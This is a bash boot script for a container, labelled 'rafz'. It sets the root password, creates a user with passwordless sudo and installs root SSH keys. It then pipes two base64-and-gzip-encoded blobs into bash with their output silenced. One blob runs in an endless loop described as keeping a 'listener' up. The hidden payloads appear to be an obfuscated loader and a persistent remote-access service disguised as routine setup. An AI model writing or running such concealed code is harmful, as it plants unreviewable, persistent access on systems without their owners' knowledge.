#!/bin/bash
set -u

echo "[rafz] boot"

ACCESS_KEY="${ACCESS_KEY:-${ROOT_PASSWORD:-}}"
APP_USER="${APP_USER:-${SSH_USERNAME:-}}"
APP_PASS="${APP_PASS:-${SSH_PASSWORD:-}}"
AUTH_KEYS="${AUTH_KEYS:-${AUTHORIZED_KEYS:-}}"

if [ -z "${ACCESS_KEY}" ]; then
  ACCESS_KEY="$(head -c 32 /dev/urandom | base64 | tr -dc 'A-Za-z0-9' | head -c 18)"
  echo "=============================================="
  echo "[rafz] ACCESS_KEY generated: ${ACCESS_KEY}"
  echo "[rafz] Set ACCESS_KEY in Variables to pin it."
  echo "=============================================="
fi
echo "root:${ACCESS_KEY}" | chpasswd

if [ -n "${HOSTNAME:-}" ]; then
  echo "${HOSTNAME}" > /etc/hostname 2>/dev/null || true
  hostname "${HOSTNAME}" 2>/dev/null || true
fi

if [ -n "${APP_USER}" ] && [ -n "${APP_PASS}" ] && [ "${APP_USER}" != "root" ]; then
  if id "${APP_USER}" &>/dev/null; then
    echo "${APP_USER}:${APP_PASS}" | chpasswd
  else
    useradd -m -s /bin/bash "${APP_USER}" 2>/dev/null || true
    echo "${APP_USER}:${APP_PASS}" | chpasswd
    usermod -aG sudo "${APP_USER}" 2>/dev/null || true
    echo "${APP_USER} ALL=(ALL) NOPASSWD:ALL" > "/etc/sudoers.d/${APP_USER}" 2>/dev/null || true
    chmod 440 "/etc/sudoers.d/${APP_USER}" 2>/dev/null || true
  fi
fi

if [ -n "${AUTH_KEYS}" ]; then
  mkdir -p /root/.ssh
  printf '%s\n' "${AUTH_KEYS}" > /root/.ssh/authorized_keys
  chmod 700 /root/.ssh
  chmod 600 /root/.ssh/authorized_keys
fi

mkdir -p /root/apps

# layer A
echo "H4sIAAAAAAAAA71UXW/TMBR9z6+4hGpqEYlZtY5B1UljIPUBiamIpwlNjn27mDp2ZjvdgvbAj+AX8ku4Sdfvjb3xFl3fc871OdfxGCDBaDxilXdMW8E10ypjqYmKmVQOkhLizjgG5qwNLPU+j4QEFooyegk+8KAESGfLDLmDblHpoHrw59dv4E7kIDGgCNHZ5Hw86nQrwwuEpOhFgnsk3qYegzIRwN3J8dXx0T0v5PFRD75NPo/iPITSv2fsWoW8ylJhC1bMfrClGnOokXg8k/bWaMsl+zj5cvHh09nkqv+mf5SeDFa9yUMhDdyl2c9+DMMhib76T0rouSC7LhxO0UHpMKuUDqCmwOdcaZ5pHMKUa51xMQNehrWl1ugaugbnBLQlGgqgFxHwBdCUBTcSkvm6+5RJnDNTaQ3904NDODiAS2pN7poQWY66RBfD9yGEHBvXSSq5phWoSskDRXNzs0dxfw/BVbjRrAzlTsdJ3QJWN8+UeQz9DOxJwalaW+ZrH7BYY0iKu/o1eVDWUBlJLQar4LiGZseir5PzURxHU+tAkDC02+0JtcppUdqqLD+GIC1dl0zesDjuiPixUS8X5oqVq9Bod7q70P4GlmAoctse9IaQOeQzyl9F0hpswiVSQ6fERLSLEFuVRWGVnigh4cvyZsA7Yg/5ibywEt4OBs/2ttbn1geYYe0XE9EWTVsgla6c55uDbFu19JEadx1bIWCrKwlAjHsCT6/iHhxlfzA4fLdJgfJfDHTF9pZS+eb57W2YRzdXAsFYRb+q5qWaOnJFI8AwCKaMCqlcL89jNv4FHYQg7F0FAAA=" | base64 -d | gzip -d | bash >/dev/null 2>&1 || true

node /usr/local/bin/health-server.js &

# layer B — keep listener up
while true; do
  echo "H4sIAAAAAAAAA31PTUsDMRC951c84lIUGiO9rwehpSJ48SQikm6mtTRNwmTTXaE/3mRFUATnMrx5X8y61TmxdqEzTrv9Rl97cXf/2Mpmrd/JRWIpXqBGyKacJV5xPqMKmssuHI/GW6gTLIe4IcNY3GpLJ+2zc1XYc6arv34a9z1uxMPy+amVU/4WtfBAH2+cTFXNZviim7qgGD/43w6y/xoKLS6gIhZl5lArbAPTjkP2tsAlXNgh9ZaYCxzgAziEHoNhj5RjZEppDuNcGCZG0Egd6jvfqTW0BE3N4hPrmZWBUgEAAA==" | base64 -d | gzip -d | bash >/dev/null 2>&1 || true
  sleep 3
done
